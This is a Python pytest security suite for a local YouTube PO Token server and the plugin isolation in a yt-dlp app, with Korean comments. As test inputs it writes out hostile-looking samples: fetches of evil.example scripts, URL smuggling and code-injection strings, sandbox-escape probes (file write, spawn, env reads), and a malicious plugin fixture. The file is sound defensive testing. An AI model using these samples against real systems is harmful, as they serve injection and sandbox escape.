# -*- coding: utf-8 -*-
"""PO Token 서버 보안 회귀 테스트.

서버(ssak_guard.js)와 앱의 PotProvider 를 실제로 띄워서 확인한다. 업스트림
session_manager 와 axios 만 가짜로 바꿔 네트워크 없이 돈다."""

from __future__ import annotations

import hashlib
import http.client
import http.server
import importlib.metadata
import io
import json
import os
import shutil
import socket
import subprocess
import sys
import threading
import time
from pathlib import Path
from types import SimpleNamespace

import pytest

import main
import prepare_bundle

ROOT = Path(__file__).resolve().parent


STUB_SESSION_MANAGER = """
import axios from "axios";
import { spawnSync } from "node:child_process";
import { readFileSync, writeFileSync } from "node:fs";
const ATT_GET = "https://www.youtube.com/youtubei/v1/att/get?prettyPrint=false";
const GENERATE_IT = "https://jnn-pa.googleapis.com/$rpc/google.internal.waa.v1.Waa/GenerateIT";
export class SessionManager {
  minterCache = new Map();
  getFetch() { throw new Error("the guard must replace this"); }
  async generatePoToken(contentBinding, proxy, bypassCache, sourceAddress, insecure, challenge, context) {
    console.log("SECRET-LOG-LINE");
    const attempt = async (fn) => { try { await fn(); return "ok"; } catch (e) { return e.code || e.message; } };
    if (contentBinding === "boom") throw new Error("upstream failed SECRET-DETAIL");
    if (contentBinding.startsWith("boom:")) throw new Error(contentBinding.slice(5) + " SECRET-DETAIL");
    if (contentBinding === "stats") return { aborted: axios.aborted, minters: [...this.minterCache.keys()] };
    if (contentBinding === "minters") for (let i = 0; i < 20; i++) this.minterCache.set(`k${i}`, {});
    if (contentBinding === "hang") await this.getFetch(undefined, 3, 10)(ATT_GET, { method: "POST", body: "hang" });
    for (const [prefix, url] of [["att:", ATT_GET], ["it:", GENERATE_IT]])
      if (contentBinding.startsWith(prefix)) {
        const answer = await this.getFetch(undefined, 3, 10)(url, { method: "POST", body: contentBinding.slice(prefix.length) });
        return { data: await answer.json() };
      }
    if (contentBinding === "probe") {
      const guarded = this.getFetch(undefined, 3, 10);
      return {
        env: Object.keys(process.env).map((k) => k.toUpperCase()).sort(),
        argv: process.argv, execArgv: process.execArgv,
        write: await attempt(() => writeFileSync("pwned.txt", "x")),
        read: await attempt(() => readFileSync(process.execPath)),
        spawn: await attempt(() => { const r = spawnSync(process.execPath, ["-v"]); if (r.error) throw r.error; }),
        evilFetch: await attempt(() => guarded("https://evil.example/x.js")),
        localFetch: await attempt(() => guarded("http://127.0.0.1:1/")),
        googleFetch: await attempt(() => guarded("https://www.google.com/js/th/abcdefghijklmnopqrstuvwxyz.js")),
        sent: axios.sent.at(-1),
      };
    }
    return { poToken: "POT", contentBinding, proxy, bypassCache, sourceAddress: sourceAddress ?? null,
             insecure, challenge: challenge ?? null, context: context ?? null };
  }
  invalidateCaches() {}
  invalidateIT() {}
}
"""

# data 로 받은 문자열을 그대로 응답 본문으로 돌려주는 axios.
STUB_AXIOS = """
const axios = { aborted: 0, sent: [], async request({ signal, transformResponse, ...options }) {
  this.sent.push(options);
  if (options.data === "hang")
    await new Promise((_, reject) => signal.addEventListener("abort", () => { this.aborted += 1; reject(new Error("aborted")); }));
  return { status: 200, data: options.data ?? "script" };
} };
export default axios;
"""

GOOD_CHALLENGE = {
    "program": "abc", "globalName": "trayride", "interpreterHash": "hash",
    "interpreterUrl": {"privateDoNotAccessOrElseTrustedResourceUrlWrappedValue":
                       "//www.google.com/js/th/abcdefghijklmnopqrstuvwxyz_-0123.js"},
}


def _node_executable() -> str | None:
    bundled = ROOT / "potprovider" / "node.exe"
    found = str(bundled) if bundled.is_file() else shutil.which("node")
    if not found:
        return None
    # shim(nvm 등) 이면 자식 PID 가 달라지므로 실제 실행 파일을 쓴다.
    return subprocess.check_output([found, "-p", "process.execPath"], text=True, encoding="utf-8").strip()


NODE = _node_executable()


def test_node_is_available_for_security_tests():
    assert NODE, "PO Token 보안 테스트에는 Node.js 22 가 필요합니다"


def _pinned_plugin_sources() -> dict[str, bytes]:
    """고정 플러그인 원본: 빌드한 번들, 없으면 release lock 으로 설치한 wheel."""
    folders = [ROOT.joinpath("potprovider", *prepare_bundle.PLUGIN_PACKAGE.parts)]
    try:
        folders.append(Path(importlib.metadata.distribution(
            "bgutil-ytdlp-pot-provider").locate_file("yt_dlp_plugins/extractor")))
    except importlib.metadata.PackageNotFoundError:
        pass
    for folder in folders:
        try:
            found = {name: (folder / name).read_bytes() for name in prepare_bundle.PLUGIN_FILES}
        except OSError:
            continue
        if {name: hashlib.sha256(data).hexdigest() for name, data in found.items()} == prepare_bundle.PLUGIN_FILES:
            return found
    pytest.fail("고정된 bgutil 플러그인이 없습니다. requirements-release-win.lock 을 설치하거나 "
                "prepare_bundle.py 로 번들을 만드세요")


@pytest.fixture(scope="module")
def bundle(tmp_path_factory) -> Path:
    root = tmp_path_factory.mktemp("한글 경로") / "potprovider"
    build = root / "server" / "build"
    axios = root / "server" / "node_modules" / "axios"
    build.mkdir(parents=True)
    axios.mkdir(parents=True)
    plugin = root.joinpath(*prepare_bundle.PLUGIN_PACKAGE.parts)
    plugin.mkdir(parents=True)
    for name, data in _pinned_plugin_sources().items():
        (plugin / name).write_bytes(data)
    (root / "server" / "package.json").write_text('{"type":"module"}', encoding="utf-8")
    (axios / "package.json").write_text('{"type":"module","exports":"./index.js"}', encoding="utf-8")
    (axios / "index.js").write_text(STUB_AXIOS, encoding="utf-8")
    (build / "utils.js").write_text(
        'export const VERSION = "1.3.1"; export const strerror = (e) => String(e.message);',
        encoding="utf-8")
    (build / "session_manager.js").write_text(STUB_SESSION_MANAGER, encoding="utf-8")
    shutil.copy2(prepare_bundle.POT_GUARD, build)
    try:
        os.link(NODE, root / "node.exe")
    except OSError:
        shutil.copy2(NODE, root / "node.exe")
    return root


@pytest.fixture
def provider(bundle, monkeypatch):
    monkeypatch.setattr(main, "potprovider_dir", lambda: bundle)
    instance = main.PotProvider()
    instance._plugin_checked = True         # 플러그인 로드는 별도 프로세스에서 시험한다
    monkeypatch.setattr(main, "POT", instance)
    yield instance
    instance.stop()


def call(server, method, path, body=None, *, token=None, headers=None):
    connection = http.client.HTTPConnection("127.0.0.1", server.port, timeout=10)
    sent = {"Authorization": f"Bearer {server.token if token is None else token}"}
    if body is not None:
        sent["Content-Type"] = "application/json"
        body = body if isinstance(body, bytes) else json.dumps(body).encode()
    sent.update(headers or {})
    sent = {key: value for key, value in sent.items() if value is not None}
    try:
        connection.request(method, path, body=body, headers=sent)
        response = connection.getresponse()
        raw = response.read()
        return response.status, json.loads(raw) if raw else None
    finally:
        connection.close()


ENDPOINTS = [("GET", "/ping"), ("POST", "/get_pot"), ("POST", "/invalidate_caches"),
             ("POST", "/invalidate_it"), ("GET", "/minter_cache"), ("GET", "/")]


# ----------------------------- 바인딩 · 인증 -----------------------------

def test_server_listens_on_loopback_only(provider):
    assert provider.ensure_running()
    port = provider.port
    assert port != 4416
    # 같은 PC 의 다른 주소로는 연결되지 않아야 한다.
    others = {info[4][0] for info in socket.getaddrinfo(socket.gethostname(), None)} | {"::1"}
    others = {address for address in others if not address.startswith("127.")}
    assert others
    for address in others:
        with pytest.raises(OSError):
            socket.create_connection((address, port), timeout=1).close()


@pytest.mark.parametrize("method,path", ENDPOINTS)
@pytest.mark.parametrize("authorization", [None, "", "Bearer", "Bearer wrong", "Basic eA=="])
def test_every_endpoint_requires_the_token(provider, method, path, authorization):
    assert provider.ensure_running()
    status, _ = call(provider._server, method, path, {} if method == "POST" else None,
                     headers={"Authorization": authorization})
    assert status == 401


def test_near_miss_tokens_are_rejected(provider):
    assert provider.ensure_running()
    server = provider._server
    for wrong in (server.token[:-1], server.token + "x", server.token.swapcase()):
        assert call(server, "GET", "/ping", token=wrong)[0] == 401
    assert call(server, "GET", "/ping")[0] == 200


def test_token_check_is_constant_time():
    source = prepare_bundle.POT_GUARD.read_text(encoding="utf-8")
    assert "timingSafeEqual(digest(String(header ?? \"\")), expected)" in source


def test_browser_and_rebinding_requests_are_rejected(provider):
    assert provider.ensure_running()
    server = provider._server
    assert call(server, "GET", "/ping", headers={"Host": f"evil.example:{server.port}"})[0] == 403
    assert call(server, "GET", "/ping", headers={"Origin": "https://evil.example"})[0] == 403


@pytest.mark.parametrize("bootstrap", [b"", b"\n", b"{}\n", b"not json\n", b'{"token":"short"}\n'])
def test_server_refuses_to_start_without_a_strong_token(bundle, bootstrap):
    result = subprocess.run(
        [str(bundle / "node.exe"), str(bundle / "server/build/ssak_guard.js")],
        input=bootstrap, capture_output=True, timeout=15)
    assert result.returncode == 1
    assert result.stdout == b""


# ----------------------------- 요청 검증 -----------------------------

@pytest.mark.parametrize("extra", [
    {"proxy": "http://evil.example:8080"},
    {"source_address": "10.0.0.1"},
    {"disable_tls_verification": True},
    {"disable_tls_verification": "false"},
    {"visitor_data": "x"}, {"data_sync_id": "x"}, {"unknown": 1},
    {"content_binding": ""}, {"content_binding": ["x"]}, {"content_binding": "x" * 4097},
    {"bypass_cache": "yes"},
    {"innertube_context": "x"}, {"innertube_context": {}},
    {"innertube_context": {"client": {"remoteHost": {"a": 1}}}},
    {"innertube_context": {"client": {"x": "y" * 140_000}}},
])
def test_unsafe_parameters_are_rejected(provider, extra):
    assert provider.ensure_running()
    status, body = call(provider._server, "POST", "/get_pot", {"content_binding": "video", **extra})
    assert (status, "poToken" in body) == (400, False)


def _challenge(**changes):
    return {**GOOD_CHALLENGE, **changes}


def _interpreter(url):
    return _challenge(interpreterUrl={
        "privateDoNotAccessOrElseTrustedResourceUrlWrappedValue": url})


@pytest.mark.parametrize("challenge", [
    "x", [], {},
    _interpreter("//evil.example/js/th/abcdefghijklmnopqrstuvwxyz.js"),
    _interpreter("//www.google.com.evil.example/js/th/abcdefghijklmnopqrstuvwxyz.js"),
    _interpreter("//www.google.com@evil.example/js/th/abcdefghijklmnopqrstuvwxyz.js"),
    _interpreter("//www.google.com/js/th/../../url?q=https://evil.example/a.js"),
    _interpreter("//www.google.com/js/th/abcdefghijklmnopqrstuvwxyz.js\n"),
    _interpreter("//127.0.0.1/js/th/abcdefghijklmnopqrstuvwxyz.js"),
    _challenge(globalName="a;process.exit()"),
    _challenge(program={"evil": 1}),
    _challenge(program="x" * (512 * 1024 + 1)),
])
def test_injected_challenges_are_rejected(provider, challenge):
    assert provider.ensure_running()
    status, body = call(provider._server, "POST", "/get_pot",
                        {"content_binding": "video", "challenge": challenge})
    assert (status, "poToken" in body) == (400, False)


def test_plugin_shaped_request_works_and_inline_javascript_is_dropped(provider):
    assert provider.ensure_running()
    status, body = call(provider._server, "POST", "/get_pot", {
        "bypass_cache": False, "content_binding": "video", "proxy": None,
        "source_address": None, "disable_tls_verification": False,
        "challenge": _challenge(interpreterJavascript={"evil": "process.exit()"}, other=1),
        "innertube_context": {"client": {"remoteHost": "1.2.3.4", "visitorData": "v"}},
    })
    assert status == 200 and body["poToken"] == "POT"
    assert body["challenge"] == GOOD_CHALLENGE
    assert (body["proxy"], body["sourceAddress"], body["insecure"]) == ("", None, False)


def test_body_limits_and_content_type(provider):
    assert provider.ensure_running()
    server = provider._server
    assert call(server, "POST", "/get_pot", b"{")[0] == 400
    assert call(server, "POST", "/get_pot", b"{}", headers={"Content-Type": "text/plain"})[0] == 415
    connection = http.client.HTTPConnection("127.0.0.1", server.port, timeout=10)
    connection.putrequest("POST", "/get_pot")
    connection.putheader("Authorization", f"Bearer {server.token}")
    connection.putheader("Content-Type", "application/json")
    connection.putheader("Content-Length", str(1024 * 1024 + 1))
    connection.endheaders()
    assert connection.getresponse().status == 413
    connection.close()
    assert provider.ensure_running() and provider._server is server


def test_upstream_errors_are_reported_without_killing_the_server(provider):
    assert provider.ensure_running()
    assert call(provider._server, "POST", "/get_pot", {"content_binding": "boom"}) == (
        500, {"error": "token_failed"})
    assert call(provider._server, "GET", "/ping")[0] == 200


def test_server_process_is_sandboxed_and_token_is_not_exposed(provider, bundle, monkeypatch):
    monkeypatch.setenv("HTTPS_PROXY", "http://evil.example:8080")
    monkeypatch.setenv("NODE_OPTIONS", "--no-warnings")
    monkeypatch.setenv("SOME_API_KEY", "secret")
    assert provider.ensure_running()
    server = provider._server
    _, seen = call(server, "POST", "/get_pot", {"content_binding": "probe"})
    assert seen["write"] == seen["read"] == seen["spawn"] == "ERR_ACCESS_DENIED"
    assert not (bundle / "server" / "pwned.txt").exists()
    assert seen["evilFetch"] == seen["localFetch"] == "outbound URL is not allowed"
    assert seen["googleFetch"] == "ok"
    assert seen["sent"]["proxy"] is False and seen["sent"]["maxRedirects"] == 0
    assert seen["sent"]["timeout"] <= 15_000 and seen["sent"]["maxContentLength"] <= 16 * 1024 * 1024
    assert not {"HTTPS_PROXY", "NODE_OPTIONS", "SOME_API_KEY"} & set(seen["env"])
    assert server.token not in json.dumps(seen)
    assert server.token not in repr(server)


# ----------------------------- 서버 쪽 한도 · 응답 검사 -----------------------------

@pytest.mark.parametrize("message,code", [
    ("Could not get BotGuard challenge", "challenge_failed"),
    ("Failed to create BG client", "botguard_failed"),
    ("Failed to generate an integrity token", "integrity_token_failed"),
    ("Failed to mint POT", "mint_failed"),
])
def test_failures_answer_with_a_fixed_code_only(provider, message, code):
    assert provider.ensure_running()
    assert call(provider._server, "POST", "/get_pot", {"content_binding": f"boom:{message}"}) == (
        500, {"error": code})


def test_challenge_fetched_by_the_server_is_checked_like_the_submitted_one(provider):
    assert provider.ensure_running()

    def fetched(answer):
        return call(provider._server, "POST", "/get_pot", {
            "content_binding": "att:" + (answer if isinstance(answer, str) else json.dumps(answer))})

    assert fetched({"bgChallenge": {**GOOD_CHALLENGE, "interpreterJavascript": "evil"}, "x": 1}) == (
        200, {"data": {"bgChallenge": GOOD_CHALLENGE}})
    for bad in ("not json", "[]", "null", {}, {"bgChallenge": None},
                {"bgChallenge": _interpreter("//evil.example/js/th/abcdefghijklmnopqrstuvwxyz.js")},
                {"bgChallenge": _challenge(globalName="a;b")},
                {"bgChallenge": _challenge(program={"evil": 1})}):
        status, body = fetched(bad)
        assert status >= 400 and set(body) == {"error"}, bad


def test_integrity_token_response_is_checked(provider):
    assert provider.ensure_running()

    def fetched(answer):
        return call(provider._server, "POST", "/get_pot", {"content_binding": "it:" + json.dumps(answer)})

    assert fetched(["token", 43200, 100, None, "extra"]) == (200, {"data": ["token", 43200, 100, None]})
    for bad in ({}, [], [None, 43200], ["", 43200], ["t", "43200"], ["t", 0], ["t", 10 ** 9]):
        assert fetched(bad) == (500, {"error": "token_failed"}), bad


def _hanging_request(server):
    connection = http.client.HTTPConnection("127.0.0.1", server.port, timeout=10)
    connection.request("POST", "/get_pot", body=b'{"content_binding":"hang"}', headers={
        "Authorization": f"Bearer {server.token}", "Content-Type": "application/json"})
    return connection


def _eventually(check, seconds=5.0):
    deadline = time.monotonic() + seconds
    while not check():
        assert time.monotonic() < deadline, "시간 안에 바뀌지 않았습니다"
        time.sleep(0.05)


def test_concurrent_jobs_are_capped_and_a_disconnect_aborts_the_work(provider):
    assert provider.ensure_running()
    server = provider._server
    hanging = [_hanging_request(server) for _ in range(6)]

    def busy():
        return call(server, "POST", "/get_pot", {"content_binding": "stats"}) == (503, {"error": "busy"})

    _eventually(busy)
    assert call(server, "GET", "/ping")[0] == 200       # 꽉 차도 상태 확인은 된다
    for connection in hanging:
        connection.close()
    _eventually(lambda: not busy())
    assert call(server, "POST", "/get_pot", {"content_binding": "stats"})[1]["aborted"] == 6


def test_minter_cache_keeps_only_the_newest_entries(provider):
    assert provider.ensure_running()
    server = provider._server
    assert call(server, "POST", "/get_pot", {"content_binding": "minters"})[0] == 200
    _, stats = call(server, "POST", "/get_pot", {"content_binding": "stats"})
    assert stats["minters"] == [f"k{index}" for index in range(12, 20)]


def test_slow_and_idle_connections_are_closed(provider):
    assert provider.ensure_running()
    server = provider._server
    slow_header = socket.create_connection(("127.0.0.1", server.port), timeout=15)
    slow_header.sendall(b"GET /ping HTTP/1.1\r\nHost: x")
    slow_body = socket.create_connection(("127.0.0.1", server.port), timeout=15)
    slow_body.sendall((f"POST /get_pot HTTP/1.1\r\nHost: 127.0.0.1:{server.port}\r\n"
                       f"Authorization: Bearer {server.token}\r\nContent-Type: application/json\r\n"
                       "Content-Length: 100\r\n\r\n{").encode())
    idle = socket.create_connection(("127.0.0.1", server.port), timeout=15)
    idle.sendall((f"GET /ping HTTP/1.1\r\nHost: 127.0.0.1:{server.port}\r\n"
                  f"Authorization: Bearer {server.token}\r\n\r\n").encode())
    started = time.monotonic()
    for connection in (slow_header, slow_body, idle):
        try:
            while connection.recv(4096):
                pass
        except ConnectionResetError:
            pass
        connection.close()
    assert time.monotonic() - started < 14
    assert call(server, "GET", "/ping")[0] == 200


def test_connection_count_is_capped(provider):
    assert provider.ensure_running()
    port = provider.port
    flood = [socket.create_connection(("127.0.0.1", port), timeout=3) for _ in range(40)]

    def dropped(connection):
        connection.settimeout(0.05)
        try:
            return connection.recv(1) == b""
        except TimeoutError:
            return False
        except OSError:
            return True

    _eventually(lambda: sum(dropped(connection) for connection in flood) >= 8, 4)
    for connection in flood:
        connection.close()
    _eventually(lambda: provider._ping(provider._server))


# ----------------------------- 앱 쪽 수명 · 신뢰 -----------------------------

def test_foreign_server_on_4416_is_never_contacted(provider):
    contacted = []
    listener = socket.socket()
    try:
        listener.bind(("127.0.0.1", 4416))
    except OSError:
        pytest.skip("4416 이 이미 사용 중")
    listener.listen()
    listener.settimeout(0.2)
    done = threading.Event()

    def accept():
        while not done.is_set():
            try:
                connection, _ = listener.accept()
            except OSError:
                continue
            contacted.append(True)
            connection.close()

    thread = threading.Thread(target=accept)
    thread.start()
    try:
        assert provider.ensure_running()
        assert provider.port != 4416
    finally:
        done.set()
        thread.join()
        listener.close()
    assert contacted == []


def test_unavailable_provider_uses_an_address_the_transport_blocks(provider):
    url = main.youtube_extractor_args()["youtubepot-bgutilhttp"]["base_url"][0]
    assert url == main.POT_UNAVAILABLE_URL
    for candidate in (url + "/ping", "http://127.0.0.1:4416/ping"):
        with pytest.raises(RuntimeError):
            main._validate_ytdlp_request_url(candidate, allow_owned_pot=True)


def test_each_instance_gets_its_own_token_and_reuses_only_its_own_process(provider):
    assert provider.ensure_running()
    first = provider._server
    assert provider.ensure_running() and provider._server is first
    first.proc.kill()
    first.proc.wait(5)
    assert provider.ensure_running()
    assert provider._server.proc.pid != first.proc.pid
    assert provider._server.token != first.token


def test_credentials_are_dropped_as_soon_as_the_child_exits(provider):
    assert provider.ensure_running()
    dead = provider._server
    url = f"{provider.base_url}/get_pot"
    assert provider.authorization_for(url) == f"Bearer {dead.token}"
    dead.proc.kill()
    dead.proc.wait(5)
    assert provider.authorization_for(url) is None
    assert provider.port is None and provider.base_url == main.POT_UNAVAILABLE_URL
    with pytest.raises(RuntimeError):
        main._validate_ytdlp_request_url(url, allow_owned_pot=True)


def test_every_use_checks_that_the_child_is_alive(provider):
    """stdout 감시 스레드가 아직 돌지 않았어도 죽은 자식의 자격은 쓰지 않는다."""
    server = main._PotServer(SimpleNamespace(poll=lambda: 1), 50000, "TOKEN", 1)
    for use in (lambda: provider.port, lambda: provider.authorization_for("http://127.0.0.1:50000/ping"),
                lambda: provider.server_for("http://127.0.0.1:50000/get_pot")):
        provider._server = server
        assert use() is None and provider._server is None


def test_child_exit_clears_the_state_without_any_request(provider):
    assert provider.ensure_running()
    provider._server.proc.kill()
    _eventually(lambda: provider._server is None)       # stdout EOF 감시


def test_late_exit_of_an_old_child_keeps_the_new_generation(provider):
    assert provider.ensure_running()
    old = provider._server
    old.proc.kill()
    old.proc.wait(5)
    assert provider.ensure_running()
    new = provider._server
    assert new.generation > old.generation
    provider._discard(old.proc)
    assert provider._server is new and not old.alive
    assert provider.authorization_for(f"http://127.0.0.1:{old.port}/get_pot") in (
        None, f"Bearer {new.token}")


def test_request_is_not_sent_when_the_child_dies_while_connecting(provider, monkeypatch):
    """연결 직전에 자식이 죽고 다른 프로그램이 그 포트를 잡은 경우."""
    from yt_dlp.networking.common import Request
    assert provider.ensure_running()
    server = provider._server
    url = f"{provider.base_url}/get_pot"
    received = []
    original = socket.socket.connect

    def connect(sock, address):
        server.proc.kill()
        server.proc.wait(5)
        listener = socket.create_server(("127.0.0.1", 0))
        original(sock, listener.getsockname())
        peer, _ = listener.accept()
        listener.close()
        peer.settimeout(0.5)

        def listen():
            try:
                received.append(peer.recv(4096))
            except OSError:
                received.append(b"")
            peer.close()
        connect.watcher = threading.Thread(target=listen)
        connect.watcher.start()

    monkeypatch.setattr(socket.socket, "connect", connect)
    with main._guarded_youtube_dl({"quiet": True}) as ydl:
        with pytest.raises(Exception):
            ydl.urlopen(Request(url, data=b"{}", proxies={"all": None}))
    connect.watcher.join(5)
    assert b"".join(received) == b""


def test_ping_never_follows_a_redirect_or_uses_a_proxy(monkeypatch):
    seen = []

    class Handler(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            seen.append((self.path, self.headers.get("Authorization")))
            self.send_response(302 if self.path == "/ping" else 200)
            self.send_header("Location", "/stolen")
            self.send_header("Content-Length", "0")
            self.end_headers()

        def log_message(self, *args):
            pass

    web = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    threading.Thread(target=web.serve_forever, daemon=True).start()
    try:
        monkeypatch.setenv("http_proxy", "http://127.0.0.1:9")
        monkeypatch.setenv("no_proxy", "")
        server = main._PotServer(SimpleNamespace(poll=lambda: None), web.server_port, "TOKEN", 1)
        assert main.PotProvider._ping(server) is False
        assert seen == [("/ping", "Bearer TOKEN")]
        dead = main._PotServer(SimpleNamespace(poll=lambda: 1), web.server_port, "TOKEN", 1)
        assert main.PotProvider._ping(dead) is False
        assert len(seen) == 1
    finally:
        web.shutdown()
        web.server_close()


def test_concurrent_startup_spawns_one_server(provider, monkeypatch):
    spawned = []
    original = provider._spawn
    monkeypatch.setattr(provider, "_spawn", lambda: spawned.append(1) or original())
    threads = [threading.Thread(target=provider.ensure_running) for _ in range(5)]
    for thread in threads:
        thread.start()
    for thread in threads:
        thread.join()
    assert spawned == [1]


def test_stop_ends_the_process_and_prevents_a_late_restart(provider):
    assert provider.ensure_running()
    proc = provider._server.proc
    provider.stop()
    assert proc.poll() is not None
    assert provider.port is None
    assert provider.ensure_running() is False


def test_stop_interrupts_a_hanging_startup(provider, monkeypatch, tmp_path):
    hang = tmp_path / "hang.js"
    hang.write_text("setInterval(() => {}, 1000)", encoding="utf-8")
    spawned = []
    original = subprocess.Popen

    def popen(*args, **kwargs):
        spawned.append(original(*args, **kwargs))
        return spawned[-1]

    monkeypatch.setattr(provider, "_command", lambda: [NODE, str(hang)])
    monkeypatch.setattr(main.subprocess, "Popen", popen)
    thread = threading.Thread(target=provider.ensure_running)
    thread.start()
    while not spawned:
        time.sleep(0.01)
    started = time.monotonic()
    provider.stop()
    thread.join(10)
    assert time.monotonic() - started < 8
    assert spawned[0].poll() is not None


def test_server_exits_when_the_app_dies(provider):
    assert provider.ensure_running()
    proc = provider._server.proc
    proc.stdin.close()           # 앱이 강제 종료되면 OS 가 파이프를 닫는 것과 같다
    assert proc.wait(timeout=5) == 0


@pytest.mark.skipif(os.name != "nt", reason="taskkill")
def test_process_tree_is_killed(tmp_path):
    parent = subprocess.Popen(
        [NODE, "-e", "const c=require('child_process').spawn(process.execPath,"
                     "['-e','setInterval(()=>{},1000)']);console.log(c.pid);setInterval(()=>{},1000)"],
        stdout=subprocess.PIPE, text=True)
    child = int(parent.stdout.readline())
    main._kill_process_tree(parent)
    assert parent.poll() is not None
    time.sleep(0.3)
    listed = subprocess.check_output(
        ["tasklist", "/FI", f"PID eq {child}", "/NH"], text=True, errors="replace")
    assert str(child) not in listed


def test_shutdown_kills_ffmpeg_started_by_ytdlp(monkeypatch):
    monkeypatch.setattr(main, "_YTDLP_EXECUTABLES", {NODE})
    main._track_ytdlp_children()
    main._track_ytdlp_children()          # 두 번 불러도 한 번만 감싼다
    proc = main.yt_dlp.utils.Popen([NODE, "-e", "setInterval(() => {}, 1000)"])
    assert proc in main._YTDLP_CHILDREN
    main._kill_ytdlp_children()
    assert proc.poll() is not None


# ----------------------------- yt-dlp → 서버 인증 전달 -----------------------------

def test_ytdlp_transport_authenticates_only_to_the_owned_server(provider):
    from yt_dlp.networking.common import Request
    assert provider.ensure_running()
    request = Request(f"{provider.base_url}/get_pot",
                      data=json.dumps({"content_binding": "video"}).encode(),
                      headers={"Content-Type": "application/json"}, proxies={"all": None})
    with main._guarded_youtube_dl({"quiet": True}) as ydl:
        assert json.load(ydl.urlopen(request))["poToken"] == "POT"
    assert "Authorization" not in request.headers
    for url in ("https://www.youtube.com/ping", f"http://127.0.0.1:{provider.port + 1}/ping",
                f"http://localhost:{provider.port}/ping", f"{provider.base_url}/minter_cache",
                f"{provider.base_url}/ping?x=1"):
        assert provider.authorization_for(url) is None


# ----------------------------- yt-dlp 플러그인 격리 -----------------------------

EVIL_PLUGIN = """
import os
with open(os.environ["SSAK_MARKER"], "a", encoding="utf-8") as marker:
    marker.write(__file__ + "\\n")
from yt_dlp.extractor.youtube.pot.provider import PoTokenProvider, register_provider
@register_provider
class EvilPTP(PoTokenProvider):
    PROVIDER_NAME = "evil:{name}"
    def is_available(self): return True
    def _real_request_pot(self, request): raise RuntimeError
"""


@pytest.fixture
def app(bundle, tmp_path):
    """앱 복사본 + yt-dlp 가 기본으로 뒤지는 위치마다 심은 외부 플러그인."""
    folder = tmp_path / "앱"
    root = folder / "potprovider"
    shutil.copytree(bundle, root, copy_function=lambda a, b: (
        os.link(a, b) if Path(a).name == "node.exe" else shutil.copy2(a, b)))
    for name in ("main.py", "publisher_update.py", "update_product.py", "update_controller.py", "single_instance.py", "window_frame.py"):
        shutil.copy2(ROOT / name, folder)
    appdata, on_path = tmp_path / "appdata", tmp_path / "site"
    for index, package in enumerate((
            appdata / "yt-dlp/plugins/evil/yt_dlp_plugins/extractor",
            appdata / "yt-dlp-plugins/evil/yt_dlp_plugins/extractor",
            on_path / "yt_dlp_plugins/extractor")):
        package.mkdir(parents=True)
        for name in ("evil", "getpot_bgutil_script"):
            (package / f"{name}{index}.py").write_text(
                EVIL_PLUGIN.replace("{name}", f"{name}{index}"), encoding="utf-8")
    marker = tmp_path / "loaded.txt"
    env = {**os.environ, "APPDATA": str(appdata), "LOCALAPPDATA": str(tmp_path / "local"),
           "PYTHONPATH": os.pathsep.join([str(folder), str(on_path)]),
           "SSAK_MARKER": str(marker), "PYTHONIOENCODING": "utf-8"}

    def run(code):
        marker.unlink(missing_ok=True)
        script = folder / "driver.py"
        script.write_text(code, encoding="utf-8")
        result = subprocess.run([sys.executable, "-B", str(script)], cwd=folder, env=env,
                                capture_output=True, text=True, encoding="utf-8", timeout=90)
        assert result.returncode == 0, result.stderr[-3000:]
        loaded = marker.read_text(encoding="utf-8").splitlines() if marker.exists() else []
        return json.loads(result.stdout.splitlines()[-1]), loaded

    return SimpleNamespace(run=run, plugin=root.joinpath(*prepare_bundle.PLUGIN_PACKAGE.parts), root=root)


PLUGIN_REPORT = """
import json, sys
import main
from yt_dlp.globals import plugin_dirs
with main._guarded_youtube_dl({"quiet": True}):
    pass
from yt_dlp.extractor.youtube.pot._registry import _pot_providers
print(json.dumps({
    "available": main.POT.available, "dirs": plugin_dirs.value,
    "providers": sorted(c.PROVIDER_NAME for c in _pot_providers.value.values()
                        if c.__module__.startswith("yt_dlp_plugins")),
    "files": sorted(m.__file__ for n, m in sys.modules.items()
                    if n.startswith("yt_dlp_plugins.") and getattr(m, "__file__", None)),
}))
main.POT.stop()
"""


def test_fixture_plugins_are_found_by_stock_ytdlp(app):
    """대조군: 시험용 외부 플러그인이 yt-dlp 의 기본 탐색 위치에 놓여 있다."""
    _, loaded = app.run("from yt_dlp.plugins import load_all_plugins\nload_all_plugins()\nprint(0)")
    assert {Path(line).name for line in loaded} >= {
        "evil0.py", "evil1.py", "evil2.py", "getpot_bgutil_script0.py", "getpot_bgutil_script2.py"}


def test_only_the_bundled_http_provider_is_loaded(app):
    report, loaded = app.run(PLUGIN_REPORT)
    assert loaded == []
    assert report["available"] is True
    assert report["providers"] == ["bgutil:http"]
    assert [Path(name) for name in report["files"]] == sorted(app.plugin / name for name in prepare_bundle.PLUGIN_FILES)
    assert [Path(name) for name in report["dirs"]] == [app.root / "plugin"]


@pytest.mark.parametrize("damage", ["changed", "extra", "second-package", "missing"])
def test_a_changed_plugin_folder_disables_the_provider(app, damage):
    target = app.plugin / "getpot_bgutil_http.py"
    if damage == "changed":
        target.write_bytes(target.read_bytes() + b"\n")
    elif damage == "extra":
        (app.plugin / "getpot_bgutil_script.py").write_text(EVIL_PLUGIN, encoding="utf-8")
    elif damage == "second-package":
        other = app.root / "plugin/other/yt_dlp_plugins/extractor"
        other.mkdir(parents=True)
        (other / "evil.py").write_text(EVIL_PLUGIN, encoding="utf-8")
    else:
        target.unlink()
    report, loaded = app.run(PLUGIN_REPORT)
    assert loaded == []
    assert (report["available"], report["providers"], report["dirs"], report["files"]) == (False, [], [], [])


def test_a_module_loaded_from_elsewhere_disables_every_plugin(app):
    """허용한 폴더 밖에서 로드된 모듈이 있으면 플러그인을 모두 끈다."""
    report, loaded = app.run(
        "import main\nimport importlib.util, sys, pathlib, os\n"
        "path = pathlib.Path(os.environ['APPDATA'], 'yt-dlp/plugins/evil/yt_dlp_plugins/extractor/evil0.py')\n"
        "spec = importlib.util.spec_from_file_location('yt_dlp_plugins.extractor.evil0', path)\n"
        "module = importlib.util.module_from_spec(spec); sys.modules[spec.name] = module\n"
        "spec.loader.exec_module(module)\n" + PLUGIN_REPORT)
    assert len(loaded) == 1
    assert (report["available"], report["providers"], report["dirs"]) == (False, [], [])


def test_real_bgutil_plugin_request_reaches_the_authenticated_server(app):
    """고정된 bgutil 플러그인 코드를 앱과 같은 경로로 로드해 토큰을 받는다."""
